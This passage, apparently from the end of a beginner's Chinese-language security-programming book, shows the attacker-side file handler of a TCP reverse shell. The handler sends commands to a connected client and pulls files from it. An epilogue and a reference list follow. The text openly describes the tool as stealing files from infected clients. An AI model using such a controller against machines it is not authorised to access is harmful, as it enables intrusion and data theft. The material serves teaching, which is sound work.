在这个方法/函数中，我们将从客户端接收一些信息。我们将把基本名称与文件扩展名分开。获取文件大小和来自客户端的进度。然后我们将创建一个新文件，并从客户端接收所有数据包，并更新进度条。

接下来，我们将把新选项包含到 *file_handler* 中。

```python
def file_handler(self, client, command):
    client.send(bytes(command, 'utf-8'))
    ack = client.recv(BUFFER_SIZE)
    if ack == b'ACK':
        pass
    data_splits = command.split(' ')
    mode = data_splits[2]
    if mode == 'r':
        self.receive_data(client)
    elif mode == 'w':
        print("\nenter QUIT to end data transfer")
        while True:
            data = str(input("--> "))
            client.send(bytes(data, 'utf-8'))
            if data == 'QUIT':
                break
        self.receive_data(client)
    elif mode == 'a':
        self.receive_file(client)
```

在这里，我们添加了新模式 *mode == 'a'*，然后调用 *receive_file(client)* 方法。一旦我们确保所有正确的数据都已添加和更新，我们就只需要测试程序了。

![](img/b8aa3a658fc105ab7c8f81194080bcf6_102_0.png)

这个程序还没有完全完善。但是，在测试时，它不必总是完美的，只要足够好完成工作即可。我们可以添加的另一个功能是从服务器向客户端发送文件。不过，这将作为你的练习。

在本章中，我们介绍了一些导入库、构建类和一些基本网络的语法。有了这些，我们能够从一个非常基本的端口扫描器开始。从那里，我们制作了一个 TCP 反向 shell，可以从受感染的客户端窃取文件。

有了这些基础和基本原理，你可以提升你的技能，并创建你自己的工具包或即时黑客工具。

## 尾声/结论

在本书中，我们进行了一段史诗般的旅程。我们从介绍 OSI 模型、CIA 三元组和网络杀伤链开始。然后我们转向了虚拟机管理程序和虚拟机。从那里，我们接触了一些基本的网络理论，为你编写第一个程序做好准备。在接下来的章节中，你设置了一些 IDE，然后编写了你的第一个程序。在编写另外三个程序之前，这是一个巨大的进步。你以一个可以通过互联网向客户端发送命令并获取其文件的程序结束了你的编程课程。这是成为网络安全专家的一大步。

然而，本书并非旨在让你成为网络安全领域的专家或黑客大师。通过介绍的技能和提供的基础知识——你可以成长并更好地理解基本原理。

我挑战你，读者，去探索网络安全的世界并扩展你的编程技能。这些原则可以在许多其他语言中使用。我建议接下来学习 JavaScript，以了解该语言中的漏洞。

## 参考文献

在撰写本书以及整个职业生涯中，我参考了一些材料来扩展我的知识。

- Oracle VirtualBox
  - https://www.virtualbox.org
- Windows 10 下载
  - https://www.microsoft.com/ca/software-download/windows10 - Windows 10
- Kali Linux 下载
  - https://www.kali.org/get-kali/#kali-virtual-machines
- 用于分组网络互联的协议
  - https://www.cs.princeton.edu

- 第一门编程语言
    - https://www.britannica.com
- Python 安装程序
    - https://www.python.org/downloads
- Python 文档
    - https://docs.python.org/3/
- JetBrains PyCharm
    - https://www.jetbrains.com/
- TCP 反向 Shell
    - https://gist.github.com/Nimis/attacker_side_script.py
    - https://github.com/Nimis